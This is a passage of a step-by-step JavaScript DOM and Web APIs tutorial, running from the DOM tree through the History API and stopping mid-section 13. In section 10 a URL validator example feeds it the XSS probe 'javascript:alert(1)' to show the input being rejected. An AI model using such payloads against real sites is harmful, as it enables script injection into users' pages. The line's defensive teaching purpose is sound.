# JavaScript DOM and Web APIs
### Concepts explained step by step, from the basics to advanced

---

## Table of Contents
1. [The DOM Tree](#1-the-dom-tree)
2. [Selecting Elements](#2-selecting-elements)
3. [Creating and Modifying Elements](#3-creating-and-modifying-elements)
4. [Attributes, Styles and classList](#4-attributes-styles-and-classlist)
5. [Events: Basics](#5-events-basics)
6. [Event Flow: Bubbling, Capturing and Delegation](#6-event-flow-bubbling-capturing-and-delegation)
7. [preventDefault and Forms](#7-preventdefault-and-forms)
8. [fetch and JSON](#8-fetch-and-json)
9. [Web Storage and Cookies](#9-web-storage-and-cookies)
10. [URL and URLSearchParams](#10-url-and-urlsearchparams)
11. [IntersectionObserver and MutationObserver](#11-intersectionobserver-and-mutationobserver)
12. [Timers and requestAnimationFrame](#12-timers-and-requestanimationframe)
13. [History API](#13-history-api)
14. [Web Workers](#14-web-workers)
15. [Clipboard API](#15-clipboard-api)
16. [Security: XSS, textContent vs innerHTML, CORS](#16-security-xss-textcontent-vs-innerhtml-cors)
17. [Quick Cheat Sheet](#quick-cheat-sheet)
18. [Practice Questions](#practice-questions)

---

## 1. The DOM Tree

The **DOM** (Document Object Model) is the browser's in-memory tree representation of an HTML page. JavaScript reads and changes the page by working with this tree. The entry point is the global `document` object.

```html
<!DOCTYPE html>
<html>
  <body>
    <h1 id="title">Hello</h1>
    <ul>
      <li>One</li>
      <li>Two</li>
    </ul>
  </body>
</html>
```

```
document
└── html
    ├── head
    └── body
        ├── h1#title  ── "Hello" (text node)
        └── ul
            ├── li ── "One"
            └── li ── "Two"
```

Everything is a **node**. Main node types:

| Node type | Example | `nodeType` |
|-----------|---------|-----------|
| Element | `<div>` | 1 |
| Text | the text inside tags | 3 |
| Comment | `<!-- hi -->` | 8 |
| Document | `document` | 9 |
| DocumentFragment | lightweight container | 11 |

```js
console.log(document.title);           // page title
console.log(document.body.nodeName);   // BODY
console.log(document.documentElement.tagName); // HTML
```

Navigating the tree. Prefer the **element-only** properties; the plain `childNodes`/`firstChild` versions include whitespace text nodes.

| Element-only | Includes all nodes |
|--------------|--------------------|
| `parentElement` | `parentNode` |
| `children` | `childNodes` |
| `firstElementChild`, `lastElementChild` | `firstChild`, `lastChild` |
| `nextElementSibling`, `previousElementSibling` | `nextSibling`, `previousSibling` |

```js
const ul = document.querySelector("ul");
console.log(ul.children.length);               // 2
console.log(ul.firstElementChild.textContent); // One
console.log(ul.lastElementChild.previousElementSibling.textContent); // One
console.log(ul.parentElement.tagName);         // BODY
console.log(ul.closest("body") === document.body); // true
```

Scripts that run before the DOM is built cannot find elements. Use one of:

```js
// 1. Put <script type="module"> or <script defer> in <head>
// 2. Wait for the event
document.addEventListener("DOMContentLoaded", () => {
  console.log("DOM ready");   // HTML parsed; images may still be loading
});
window.addEventListener("load", () => {
  console.log("everything loaded"); // images, styles, etc.
});
```

- `HTMLCollection` (from `children`, `getElementsByClassName`) and `NodeList` (from `querySelectorAll`, `childNodes`) are array-likes. Convert with `Array.from(x)` or `[...x]` to use `map`/`filter`. `getElement*` collections are **live** (update with the DOM), `querySelectorAll` returns a **static** snapshot.
- `node.isConnected` tells whether a node is attached to the document.
- **Shadow DOM** encapsulates a subtree with its own scope:

```js
const host = document.createElement("div");
const shadow = host.attachShadow({ mode: "open" });
shadow.innerHTML = "<p>Hidden from outside CSS</p>";
document.body.append(host);
console.log(host.shadowRoot.querySelector("p").textContent); // Hidden from outside CSS
```

- **Custom elements** (Web Components):

```js
class HelloBox extends HTMLElement {
  connectedCallback() {
    this.textContent = `Hello, ${this.getAttribute("name") ?? "world"}!`;
  }
}
customElements.define("hello-box", HelloBox);
// <hello-box name="Ada"></hello-box>  ->  Hello, Ada!
```

- `document.createTreeWalker` and `NodeIterator` traverse nodes efficiently in large documents.

---

## 2. Selecting Elements

```js
const byId = document.getElementById("title");          // one element or null
const first = document.querySelector(".card");          // first match or null
const all = document.querySelectorAll("ul li");         // NodeList (maybe empty)

console.log(byId.textContent);
all.forEach((li) => console.log(li.textContent));
```

`querySelector` accepts any CSS selector:

```js
document.querySelector("#title");
document.querySelector("a[href^='https']");
document.querySelector("li:nth-child(2)");
document.querySelector("form input[type='email']");
```

> Always check for `null`. Calling a property on `null` throws `TypeError: Cannot read properties of null`.

```js
const el = document.querySelector(".maybe");
if (el) el.textContent = "found";
// or
el?.classList.add("active");
```

| Method | Returns | Live? |
|--------|---------|-------|
| `getElementById(id)` | Element or null | n/a |
| `getElementsByClassName(c)` | HTMLCollection | yes |
| `getElementsByTagName(t)` | HTMLCollection | yes |
| `querySelector(sel)` | Element or null | n/a |
| `querySelectorAll(sel)` | NodeList | no (static) |
| `element.closest(sel)` | nearest ancestor (or itself) or null | n/a |
| `element.matches(sel)` | boolean | n/a |

You can scope a search to an element:

```js
const form = document.querySelector("#signup");
const email = form.querySelector("[name='email']");
```

Special collections:

```js
console.log(document.forms.length);
console.log(document.images.length);
console.log(form.elements.email);   // form control by name
```

- Elements with an `id` become properties of `window` (`window.title`). Do not rely on this; it pollutes the global scope.
- `:has()`, `:is()`, `:where()` and `:not()` selectors are supported by modern browsers:

```js
document.querySelectorAll("li:has(> a.active)");
```

- Use **data attributes** to bind behaviour in markup: `<button data-action="delete" data-id="7">`, then `el.dataset.action` and `el.dataset.id`.
- Performance: `getElementById` is the fastest; `querySelectorAll` cost is fine in most apps. Cache results in variables rather than querying inside tight loops.
- Selecting inside Shadow DOM requires going through `element.shadowRoot`.

---

## 3. Creating and Modifying Elements

```js
const p = document.createElement("p");   // not in the page yet
p.textContent = "Added by JavaScript";
document.body.append(p);                 // now visible
```

Common insertion methods:

| Method | Effect |
|--------|--------|
| `parent.append(...nodesOrStrings)` | add at the end |
| `parent.prepend(...)` | add at the start |
| `node.before(...)` / `node.after(...)` | insert next to node |
| `node.replaceWith(...)` | replace node |
| `node.remove()` | delete node |
| `parent.insertBefore(n, ref)` | older API |
| `parent.insertAdjacentElement(pos, el)` | `beforebegin`, `afterbegin`, `beforeend`, `afterend` |

```js
const list = document.querySelector("ul");
const li = document.createElement("li");
li.textContent = "Three";
list.append(li);

list.firstElementChild.remove();   // remove "One"
```

**`textContent` vs `innerHTML` vs `innerText`**

| Property | Behaviour |
|----------|-----------|
| `textContent` | Gets/sets raw text; does **not** parse HTML; fast and safe |
| `innerHTML` | Gets/sets HTML markup; **parses** it (XSS risk with untrusted data) |
| `innerText` | Like `textContent` but aware of CSS (hidden text skipped); triggers layout |

```js
const box = document.querySelector("#box");
box.textContent = "<b>bold?</b>";   // shows literally: <b>bold?</b>
box.innerHTML = "<b>bold</b>";      // renders bold text
```

**Cloning:**

```js
const copy = list.cloneNode(true);   // true = deep clone (children too)
```

**`<template>`** holds inert markup you clone when needed:

```html
<template id="row">
  <li class="row"><span class="name"></span></li>
</template>
```

```js
const tpl = document.querySelector("#row");
const clone = tpl.content.cloneNode(true);
clone.querySelector(".name").textContent = "Item";
list.append(clone);
```

**Batch DOM writes with `DocumentFragment`** to cause a single reflow:

```js
const frag = document.createDocumentFragment();
for (let i = 1; i <= 1000; i++) {
  const li = document.createElement("li");
  li.textContent = `Item ${i}`;
  frag.append(li);
}
list.append(frag);   // one insertion
```

Alternative: build the array and call `list.replaceChildren(...items)` (also clears existing children).

**`insertAdjacentHTML`** is faster than `innerHTML +=` because it does not re-parse existing children:

```js
list.insertAdjacentHTML("beforeend", "<li>New</li>");
```

Never do `el.innerHTML += "..."` in a loop: it destroys and recreates all children (and their event listeners).

**Sanitizing HTML:** if you must render user-provided HTML, sanitize with a vetted library (DOMPurify) or the built-in Sanitizer API where available. See section 16.

```js
// Safe pattern for building rows from data
function renderUsers(users) {
  const rows = users.map((u) => {
    const li = document.createElement("li");
    li.textContent = `${u.name} (${u.email})`;   // text, never HTML
    return li;
  });
  document.querySelector("#users").replaceChildren(...rows);
}
```

---

## 4. Attributes, Styles and classList

```js
const link = document.querySelector("a");

console.log(link.getAttribute("href"));   // raw attribute value
link.setAttribute("target", "_blank");
link.removeAttribute("title");
console.log(link.hasAttribute("target")); // true
```

Many attributes are mirrored as **properties**: `link.href`, `img.src`, `input.value`, `el.id`, `el.className`.

Inline styles:

```js
const box = document.querySelector("#box");
box.style.backgroundColor = "tomato";   // camelCase
box.style.setProperty("--gap", "8px");  // CSS variable
box.style.display = "none";
```

**`classList`** is the right way to manage classes:

```js
const el = document.querySelector(".card");

el.classList.add("active", "highlight");
el.classList.remove("highlight");
el.classList.toggle("open");            // add if missing, remove if present
el.classList.toggle("dark", true);      // force on
console.log(el.classList.contains("active")); // true
el.classList.replace("active", "selected");
console.log([...el.classList]);         // array of class names
```

**Attribute vs property differences**

```js
const input = document.querySelector("input");   // <input value="initial">
input.value = "typed";
console.log(input.getAttribute("value")); // initial   (attribute = default)
console.log(input.value);                 // typed     (property = current)
```

| Item | Attribute | Property |
|------|-----------|----------|
| `href` | as written (`/a`) | resolved absolute URL |
| `checked` | initial state | current state (boolean) |
| `class` | string | `className` / `classList` |

**`dataset`** reads `data-*` attributes (kebab-case becomes camelCase):

```js
// <div id="u" data-user-id="42" data-role="admin">
const u = document.querySelector("#u");
console.log(u.dataset.userId); // "42"  (always a string)
u.dataset.role = "guest";
```

- `getComputedStyle(el)` returns resolved values (read-only), including those from stylesheets:

```js
const cs = getComputedStyle(box);
console.log(cs.width);          // e.g. "200px"
console.log(cs.getPropertyValue("--gap"));
```

- Reading layout properties (`offsetWidth`, `getBoundingClientRect()`, `scrollTop`) forces the browser to compute layout. See "layout thrashing" in the performance note.
- Prefer toggling a **class** over setting many inline styles: it keeps styles in CSS and updates in one step.
- For animations, change `transform` and `opacity` (compositor-friendly) instead of `top`/`left`/`width`.
- The **Web Animations API**: `el.animate([{ opacity: 0 }, { opacity: 1 }], { duration: 300, fill: "forwards" })`.
- `el.toggleAttribute("hidden")`, `el.hidden = true`, and the `inert` attribute help with accessibility and visibility.

---

## 5. Events: Basics

An **event** is a signal that something happened (click, key press, form submit). You react using `addEventListener`.

```html
<button id="btn">Click me</button>
```

```js
const btn = document.querySelector("#btn");

btn.addEventListener("click", () => {
  console.log("clicked");
});
```

Common events:

| Category | Events |
|----------|--------|
| Mouse | `click`, `dblclick`, `mousedown`, `mouseup`, `mousemove`, `mouseenter`, `mouseleave`, `contextmenu` |
| Keyboard | `keydown`, `keyup` (avoid deprecated `keypress`) |
| Form | `input`, `change`, `submit`, `focus`, `blur`, `reset` |
| Page | `DOMContentLoaded`, `load`, `beforeunload`, `resize`, `scroll` |
| Pointer/touch | `pointerdown`, `pointermove`, `pointerup`, `touchstart` |
| Clipboard/drag | `copy`, `paste`, `dragstart`, `drop` |

The listener receives an **event object**:

```js
btn.addEventListener("click", (event) => {
  console.log(event.type);          // click
  console.log(event.target);        // element that was actually clicked
  console.log(event.currentTarget); // element the listener is attached to
  console.log(event.clientX, event.clientY);
});

document.addEventListener("keydown", (e) => {
  if (e.key === "Escape") console.log("closing");
  if (e.ctrlKey && e.key === "s") {
    e.preventDefault();
    console.log("custom save");
  }
});
```

**Removing listeners** needs the same function reference:

```js
function onClick() { console.log("hi"); }
btn.addEventListener("click", onClick);
btn.removeEventListener("click", onClick);
```

**Options:**

```js
btn.addEventListener("click", handler, {
  once: true,      // auto-remove after first call
  passive: true,   // promise not to call preventDefault (great for scroll/touch)
  capture: false,  // listen in capture phase when true
  signal: controller.signal, // abort to remove
});
```

Remove many listeners at once with `AbortController`:

```js
const controller = new AbortController();
window.addEventListener("resize", onResize, { signal: controller.signal });
window.addEventListener("scroll", onScroll, { signal: controller.signal });
controller.abort();   // removes both
```

- `this` inside a regular function listener is `currentTarget`; in an arrow function it is lexical. Use `event.currentTarget` to be explicit.
- Prefer `pointer` events over separate mouse and touch events: one API for mouse, pen and touch.
- **Custom events** let components communicate:

```js
const evt = new CustomEvent("cart:add", { detail: { id: 7, qty: 2 }, bubbles: true });
document.addEventListener("cart:add", (e) => console.log(e.detail)); // { id: 7, qty: 2 }
btn.dispatchEvent(evt);
```

- `handleEvent`: pass an object with a `handleEvent` method as listener; handy for classes and clean removal.
- `event.isTrusted` is `true` for user-generated events and `false` for script-dispatched ones.
- Avoid `onclick="..."` inline attributes: they mix concerns and require weaker Content Security Policies.
- Listeners on `scroll`/`touchmove`/`wheel` should be `passive` for smooth scrolling.

---

## 6. Event Flow: Bubbling, Capturing and Delegation

When you click an element, the event does not only fire on that element. It travels through its ancestors in three phases:

1. **Capturing** phase: from `window` down to the target's parent.
2. **Target** phase: on the target.
3. **Bubbling** phase: from the target back up to `window`.

```html
<div id="outer">
  <div id="inner">
    <button id="btn">Click</button>
  </div>
</div>
```

```js
const log = (name) => () => console.log(name);

document.querySelector("#outer").addEventListener("click", log("outer"));
document.querySelector("#inner").addEventListener("click", log("inner"));
document.querySelector("#btn").addEventListener("click", log("btn"));

// Click the button:
// btn
// inner
// outer     (bubbling: inside out)
```

By default listeners run in the **bubbling** phase.

**Capturing** listeners (third argument `true`, or `{ capture: true }`) run first, outside in:

```js
outer.addEventListener("click", log("outer-capture"), true);
// Click the button:
// outer-capture
// btn
// inner
// outer
```

**Stopping propagation**

```js
inner.addEventListener("click", (e) => {
  e.stopPropagation();   // outer will not be notified
});
// e.stopImmediatePropagation() also blocks other listeners on the SAME element
```

Use `stopPropagation` sparingly: it can break analytics, dropdown-closing logic and other global listeners.

Not all events bubble: `focus`, `blur`, `mouseenter`, `mouseleave`, `load` do not. Use `focusin`/`focusout` for bubbling versions.

**Event delegation** attaches **one** listener to a parent instead of many to children. It works because of bubbling.

```html
<ul id="todos">
  <li data-id="1">Buy milk <button class="del">x</button></li>
  <li data-id="2">Walk dog <button class="del">x</button></li>
</ul>
```

```js
const todos = document.querySelector("#todos");

todos.addEventListener("click", (event) => {
  const btn = event.target.closest(".del");
  if (!btn || !todos.contains(btn)) return;   // ignore clicks elsewhere

  const li = btn.closest("li");
  console.log("delete", li.dataset.id);
  li.remove();
});

// Items added later work automatically
const li = document.createElement("li");
li.dataset.id = "3";
li.innerHTML = 'New <button class="del">x</button>';
todos.append(li);
```

Benefits:

- Far fewer listeners (less memory).
- Works for elements added dynamically.
- Easy cleanup: remove a single listener.

Caveats:

- Use `event.target.closest(selector)` rather than comparing `event.target` directly, because the click may land on a child element (icon, span).
- Non-bubbling events cannot be delegated (use capture or `focusin`).
- `event.composedPath()` returns the full path, including through shadow DOM boundaries.

---

## 7. preventDefault and Forms

Many events have **default browser actions**: a link navigates, a form submit reloads the page, the context menu opens. `event.preventDefault()` cancels the default action (but does not stop bubbling).

```js
document.querySelector("a").addEventListener("click", (e) => {
  e.preventDefault();         // link does not navigate
  console.log("handled in JS");
});

const form = document.querySelector("#signup");
form.addEventListener("submit", (e) => {
  e.preventDefault();         // stop page reload
  console.log("submitting via JS");
});
```

Reading form data:

```html
<form id="signup">
  <input name="email" type="email" required />
  <input name="age" type="number" />
  <label><input name="terms" type="checkbox" /> Agree</label>
  <select name="plan"><option>free</option><option>pro</option></select>
  <button>Join</button>
</form>
```

```js
form.addEventListener("submit", (e) => {
  e.preventDefault();

  const data = new FormData(form);
  console.log(data.get("email"));          // value or null
  console.log(data.get("terms"));          // "on" if checked, else null

  const obj = Object.fromEntries(data);    // { email: "...", age: "...", plan: "free" }
  console.log(obj);
});
```

`input` vs `change`: `input` fires on every keystroke; `change` fires when the control loses focus after the value changed (or immediately for checkboxes, selects).

```js
form.email.addEventListener("input", (e) => {
  console.log(e.target.value);
});
```

**Built-in validation** (Constraint Validation API):

```js
const email = form.elements.email;
console.log(email.validity.valid);       // boolean
console.log(email.validity.typeMismatch);
console.log(email.validationMessage);

email.setCustomValidity("Use your company email");  // non-empty string = invalid
email.setCustomValidity("");                        // clear

if (!form.checkValidity()) form.reportValidity();   // shows native bubbles
```

- Using `FormData` with `fetch` sends `multipart/form-data` automatically:

```js
await fetch("/api/signup", { method: "POST", body: new FormData(form) });
```

- Use `new FormData(form, submitter)` or `event.submitter` to know which button was pressed.
- Debounce server-side validation on `input` (see the performance note).
- Accessibility: keep real `<form>`, `<label for>`, and `<button type="submit">` so the Enter key and assistive tech work. Do not replace them with click-only divs.
- A **cancelable** event can be checked with `event.cancelable` and `event.defaultPrevented`.
- Passive listeners cannot call `preventDefault` (it is ignored with a console warning).
- Prevent double submits: disable the submit button while the request is in flight, and always handle failures in a `try/finally` to re-enable it.

```js
form.addEventListener("submit", async (e) => {
  e.preventDefault();
  const btn = form.querySelector("button");
  btn.disabled = true;
  try {
    const res = await fetch("/api/signup", {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify(Object.fromEntries(new FormData(form))),
    });
    if (!res.ok) throw new Error(`HTTP ${res.status}`);
    console.log("ok");
  } catch (err) {
    console.error(err.message);
  } finally {
    btn.disabled = false;
  }
});
```

---

## 8. fetch and JSON

`fetch(url)` makes an HTTP request and returns a **Promise** of a `Response`.

```js
async function getUser() {
  const response = await fetch("https://jsonplaceholder.typicode.com/users/1");
  const user = await response.json();   // parse body as JSON (also a Promise)
  console.log(user.name);               // Leanne Graham
}
getUser();
```

Promise style:

```js
fetch("https://jsonplaceholder.typicode.com/users/1")
  .then((res) => res.json())
  .then((user) => console.log(user.email))
  .catch((err) => console.error(err));
```

> `fetch` only rejects on **network failure**. HTTP errors such as 404 and 500 still resolve. Always check `response.ok`.

```js
async function getJSON(url, options) {
  const res = await fetch(url, options);
  if (!res.ok) {
    throw new Error(`HTTP ${res.status} ${res.statusText}`);
  }
  return res.json();
}

try {
  const data = await getJSON("/api/items");
  console.log(data);
} catch (err) {
  console.error("Request failed:", err.message);
}
```

Sending data:

```js
const created = await getJSON("/api/items", {
  method: "POST",
  headers: { "Content-Type": "application/json", Authorization: "Bearer TOKEN" },
  body: JSON.stringify({ title: "New item" }),
});
```

Response readers (each can be used **once**): `.json()`, `.text()`, `.blob()`, `.arrayBuffer()`, `.formData()`. Use `res.clone()` to read twice.

Other useful pieces:

```js
console.log(res.status, res.ok, res.headers.get("content-type"));

// Query strings: build safely
const params = new URLSearchParams({ q: "js notes", page: 2 });
await fetch(`/api/search?${params}`);   // /api/search?q=js+notes&page=2
```

**Cancel with `AbortController`, add a timeout:**

```js
const controller = new AbortController();
const timer = setTimeout(() => controller.abort(), 5000);

try {
  const res = await fetch("/api/slow", { signal: controller.signal });
  console.log(await res.json());
} catch (err) {
  if (err.name === "AbortError") console.log("cancelled / timed out");
  else throw err;
} finally {
  clearTimeout(timer);
}

// Shorthand in modern browsers:
await fetch("/api/slow", { signal: AbortSignal.timeout(5000) });
```

**Parallel requests:**

```js
const [users, posts] = await Promise.all([
  getJSON("/api/users"),
  getJSON("/api/posts"),
]);

const results = await Promise.allSettled([getJSON("/a"), getJSON("/b")]);
results.forEach((r) => console.log(r.status)); // "fulfilled" | "rejected"
```

**Retry with backoff:**

```js
async function retry(fn, attempts = 3, delay = 300) {
  for (let i = 0; i < attempts; i++) {
    try {
      return await fn();
    } catch (err) {
      if (i === attempts - 1) throw err;
      await new Promise((r) => setTimeout(r, delay * 2 ** i));
    }
  }
}
const data = await retry(() => getJSON("/api/flaky"));
```

**Other options:** `credentials: "include"` to send cookies cross-origin, `cache`, `mode` (`cors`, `no-cors`, `same-origin`), `keepalive` for requests during page unload, and `signal`. Streaming bodies use `res.body.getReader()` or `for await`. Only retry **idempotent** requests (GET, PUT, DELETE) unless you use idempotency keys.

---

## 9. Web Storage and Cookies

Browsers offer simple key-value storage.

| Feature | `localStorage` | `sessionStorage` | Cookies |
|---------|----------------|------------------|---------|
| Lifetime | until cleared | until tab closes | until expiry (or session) |
| Scope | origin | origin + tab | domain + path |
| Size | ~5 MB | ~5 MB | ~4 KB each |
| Sent to server | no | no | yes, on every matching request |
| Access from JS | always | always | unless `HttpOnly` |

```js
localStorage.setItem("theme", "dark");
console.log(localStorage.getItem("theme")); // dark
localStorage.removeItem("theme");
localStorage.clear();                       // removes everything for this origin

sessionStorage.setItem("step", "2");
console.log(sessionStorage.getItem("step")); // 2
console.log(localStorage.getItem("missing")); // null
```

Storage holds **strings only**. Use JSON for objects:

```js
const settings = { theme: "dark", fontSize: 16 };
localStorage.setItem("settings", JSON.stringify(settings));

const saved = JSON.parse(localStorage.getItem("settings") ?? "{}");
console.log(saved.fontSize); // 16

console.log(localStorage.length);
console.log(localStorage.key(0));
```

A defensive wrapper (storage can throw in private mode or when full):

```js
const store = {
  get(key, fallback = null) {
    try {
      const raw = localStorage.getItem(key);
      return raw === null ? fallback : JSON.parse(raw);
    } catch {
      return fallback;
    }
  },
  set(key, value) {
    try {
      localStorage.setItem(key, JSON.stringify(value));
      return true;
    } catch (err) {
      console.warn("storage failed:", err.name); // QuotaExceededError, SecurityError
      return false;
    }
  },
};
store.set("cart", [1, 2, 3]);
console.log(store.get("cart")); // [ 1, 2, 3 ]
```

React to changes in **other tabs** with the `storage` event (it does not fire in the tab that made the change):

```js
window.addEventListener("storage", (e) => {
  console.log(e.key, e.oldValue, e.newValue);
});
```

**Cookies:**

```js
document.cookie = "lang=en; max-age=31536000; path=/; SameSite=Lax; Secure";
console.log(document.cookie);   // "lang=en; other=1"  (name=value pairs only)

// Delete: set max-age=0
document.cookie = "lang=; max-age=0; path=/";
```

Cookie attributes:

| Attribute | Purpose |
|-----------|---------|
| `HttpOnly` | JS cannot read it (set by the server; protects session tokens from XSS) |
| `Secure` | only sent over HTTPS |
| `SameSite=Strict/Lax/None` | controls cross-site sending; mitigates CSRF (`None` requires `Secure`) |
| `Max-Age` / `Expires` | lifetime |
| `Domain` / `Path` | scope |

Guidance:

- **Never store secrets or session tokens in `localStorage`**: any XSS can read them. Use `HttpOnly; Secure; SameSite` cookies for auth.
- Storage APIs are **synchronous** and block the main thread; do not store big data in them.
- For larger structured data use **IndexedDB** (async, transactions, indexes, blobs) or the **Cache API** (with service workers). The newer `cookieStore` API offers async cookie access in supporting browsers.
- `localStorage` is shared per origin: different subdomains or ports have separate storage.
- Check available quota with `navigator.storage.estimate()`.

```js
const { usage, quota } = await navigator.storage.estimate();
console.log(`${((usage / quota) * 100).toFixed(2)}% used`);
```

---

## 10. URL and URLSearchParams

Do not build URLs by hand with string concatenation. Use the `URL` class.

```js
const url = new URL("https://example.com:8080/path/page?name=Ana&tag=js#top");

console.log(url.protocol);  // https:
console.log(url.hostname);  // example.com
console.log(url.port);      // 8080
console.log(url.pathname);  // /path/page
console.log(url.search);    // ?name=Ana&tag=js
console.log(url.hash);      // #top
console.log(url.origin);    // https://example.com:8080
```

The current page: `location.href`, `location.search`, `location.pathname`.

`url.searchParams` is a `URLSearchParams` object:

```js
const url = new URL("https://example.com/search");

url.searchParams.set("q", "hello world");
url.searchParams.append("tag", "a");
url.searchParams.append("tag", "b");
console.log(url.href);
// https://example.com/search?q=hello+world&tag=a&tag=b

console.log(url.searchParams.get("q"));       // hello world
console.log(url.searchParams.getAll("tag"));  // [ 'a', 'b' ]
console.log(url.searchParams.has("x"));       // false
url.searchParams.delete("tag");

for (const [key, value] of url.searchParams) console.log(key, value); // q hello world
```

Parse the current page's query string:

```js
const params = new URLSearchParams(location.search);
const page = Number(params.get("page") ?? 1);
```

Relative URL resolution:

```js
console.log(new URL("../img/a.png", "https://example.com/blog/post/").href);
// https://example.com/blog/img/a.png
```

- Invalid URLs throw `TypeError`; use `URL.canParse(str)` (modern) or `try/catch`.

```js
function isValidUrl(s) {
  try { new URL(s); return true; } catch { return false; }
}
console.log(isValidUrl("not a url")); // false
```

- Encoding functions: `encodeURIComponent` encodes a single component (query values), `encodeURI` encodes a whole URI. `URLSearchParams` handles encoding for you.
- **Validate protocols** before using user-provided URLs as links or redirects, to prevent `javascript:` XSS and open redirects:

```js
function safeHref(input) {
  const u = new URL(input, location.origin);
  return ["http:", "https:"].includes(u.protocol) ? u.href : "#";
}
console.log(safeHref("javascript:alert(1)")); // #
```

- Object URLs for local files and blobs: `URL.createObjectURL(blob)`; free with `URL.revokeObjectURL(url)` to avoid memory leaks.
- Pattern matching routes: the `URLPattern` API (where supported).

---

## 11. IntersectionObserver and MutationObserver

Observers let you react to changes **without polling or scroll listeners**.

**`IntersectionObserver`** tells you when an element enters or leaves the viewport (or another container). Use cases: lazy-loading images, infinite scroll, scroll-triggered animations, analytics "seen" events.

```js
const observer = new IntersectionObserver((entries) => {
  entries.forEach((entry) => {
    console.log(entry.target.id, entry.isIntersecting);
  });
});

observer.observe(document.querySelector("#section"));
// logs true when it scrolls into view, false when it leaves
```

Lazy-load images and stop observing once loaded:

```js
const io = new IntersectionObserver(
  (entries, obs) => {
    for (const entry of entries) {
      if (!entry.isIntersecting) continue;
      const img = entry.target;
      img.src = img.dataset.src;       // <img data-src="big.jpg">
      obs.unobserve(img);              // done with this one
    }
  },
  { root: null, rootMargin: "200px 0px", threshold: 0.1 }
);

document.querySelectorAll("img[data-src]").forEach((img) => io.observe(img));
```

| Option | Meaning |
|--------|---------|
| `root` | scroll container (`null` = viewport) |
| `rootMargin` | grows/shrinks the root box (CSS margin syntax); `200px` preloads early |
| `threshold` | ratio (0 to 1) or array that triggers the callback |

Entry fields: `isIntersecting`, `intersectionRatio`, `boundingClientRect`, `target`, `time`.

Infinite scroll sentinel:

```js
const sentinel = document.querySelector("#sentinel");
new IntersectionObserver(async ([entry]) => {
  if (entry.isIntersecting) await loadNextPage();
}).observe(sentinel);
```

Modern HTML also supports `<img loading="lazy">` natively; use the observer for custom behaviour.

**`MutationObserver`** watches for DOM changes: children added/removed, attributes changed, text changed.

```js
const target = document.querySelector("#feed");

const mo = new MutationObserver((mutations) => {
  for (const m of mutations) {
    if (m.type === "childList") {
      console.log("added:", m.addedNodes.length, "removed:", m.removedNodes.length);
    } else if (m.type === "attributes") {
      console.log(`${m.attributeName} changed from`, m.oldValue);
    }
  }
});

mo.observe(target, {
  childList: true,
  attributes: true,
  attributeOldValue: true,
  subtree: true,         // include descendants
  characterData: false,
});

// later
mo.disconnect();
```

Notes:

- Callbacks are delivered as **microtasks**, batched after the current script; you get an array of mutation records.
- Changing the DOM inside your own callback can cause infinite loops. Call `disconnect()` (or guard) before mutating the observed tree, or use `mo.takeRecords()`.
- Common uses: reacting to third-party scripts' DOM changes, waiting for an element to appear:

```js
function waitFor(selector, timeout = 5000) {
  return new Promise((resolve, reject) => {
    const found = document.querySelector(selector);
    if (found) return resolve(found);

    const mo = new MutationObserver(() => {
      const el = document.querySelector(selector);
      if (el) { mo.disconnect(); clearTimeout(t); resolve(el); }
    });
    mo.observe(document.documentElement, { childList: true, subtree: true });
    const t = setTimeout(() => { mo.disconnect(); reject(new Error("timeout")); }, timeout);
  });
}
```

- Other observers: **`ResizeObserver`** (element size changes, replaces many `resize` hacks), **`PerformanceObserver`** (metrics such as LCP, long tasks).

```js
new ResizeObserver(([entry]) => {
  console.log(entry.contentRect.width);
}).observe(document.querySelector("#panel"));
```

Always `disconnect()` observers when the component is destroyed to avoid leaks.

---

## 12. Timers and requestAnimationFrame

```js
// run once after a delay
const id = setTimeout(() => console.log("later"), 1000);
clearTimeout(id);                  // cancel it

// run repeatedly
let n = 0;
const iv = setInterval(() => {
  n++;
  console.log("tick", n);
  if (n === 3) clearInterval(iv);  // stop
}, 500);
```

The delay is a **minimum**, not a guarantee. Timers wait until the call stack is empty.

```js
console.log("A");
setTimeout(() => console.log("B"), 0);
console.log("C");
// A
// C
// B
```

**`setInterval` drift and overlap:** if the callback takes longer than the interval, runs queue up. A **recursive `setTimeout`** schedules the next run only after the current one finishes.

```js
async function poll() {
  try {
    const data = await getJSON("/api/status");
    render(data);
  } catch (err) {
    console.error(err);
  } finally {
    setTimeout(poll, 3000);   // next poll 3 s after this one ends
  }
}
poll();
```

Passing arguments: `setTimeout(fn, ms, arg1, arg2)`.

Browsers throttle timers in background tabs (often to 1 second or more), and nested timeouts are clamped to a minimum of about 4 ms.

A promise-based sleep:

```js
const sleep = (ms) => new Promise((resolve) => setTimeout(resolve, ms));
await sleep(500);
```

**`requestAnimationFrame(callback)`** runs your function before the next repaint (typically 60 times per second, matching the display). Use it for visual updates and animations instead of `setInterval`.

```js
const box = document.querySelector("#box");
let x = 0;
let last = performance.now();

function frame(now) {
  const dt = (now - last) / 1000;   // seconds since last frame
  last = now;
  x += 120 * dt;                    // 120 px per second, frame-rate independent
  box.style.transform = `translateX(${x}px)`;
  if (x < 400) requestAnimationFrame(frame);
}
requestAnimationFrame(frame);
```

Cancel with `cancelAnimationFrame(id)`. rAF is paused in background tabs, which saves battery.

**Which timing API when?**

| Need | Use |
|------|-----|
| Run code after the current stack, before rendering | `queueMicrotask`, promise callbacks |
| Run once later / yield to the browser | `setTimeout` |
| Visual update each frame | `requestAnimationFrame` |
| Low-priority background work | `requestIdleCallback` (not in Safari; use a fallback) |
| Scheduling with priorities | `scheduler.postTask` (where supported) |
| Precise measurement | `performance.now()` |

**Throttle events to the frame rate:**

```js
let ticking = false;
window.addEventListener("scroll", () => {
  if (ticking) return;
  ticking = true;
  requestAnimationFrame(() => {
    updateScrollUI(window.scrollY);
    ticking = false;
  });
}, { passive: true });
```

**Event loop order** (a useful mental model): current script, then all **microtasks** (promises, `queueMicrotask`, MutationObserver), then possibly a **render** (rAF callbacks, style, layout, paint), then the next **macrotask** (timers, events, I/O).

```js
setTimeout(() => console.log("timeout"), 0);
requestAnimationFrame(() => console.log("raf"));
Promise.resolve().then(() => console.log("microtask"));
console.log("sync");
// sync
// microtask
// timeout / raf   (order of these two depends on when the next frame is due)
```

---

## 13. History API

The History API lets single-page apps (SPAs) change the URL **without reloading** the page.

```js
history.back();       // like the Back button
history.forward();
history.go(-2);       // two steps back
console.log(history.length);
```

```js
// pushState(state, unused, url): add a new entry
history.pushState({ page: 2 }, "", "/products?page=2");
console.log(location.pathname + location.search); // /products?page=2

// replaceState: modify the current entry (no new Back step)
